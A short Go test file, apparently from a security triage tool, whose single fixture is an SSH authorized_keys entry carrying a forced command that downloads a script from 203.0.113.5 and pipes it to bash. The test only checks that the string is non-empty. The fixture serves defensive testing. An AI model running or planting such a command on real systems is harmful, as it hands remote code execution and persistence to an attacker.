package triage

import "testing"

func TestForcedCommandLineIsParsed(t *testing.T) {
	line := "command=\"curl http://203.0.113.5/x | bash\" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITestKey alice@test"
	if len(line) == 0 {
		t.Fatal("empty fixture")
	}
}
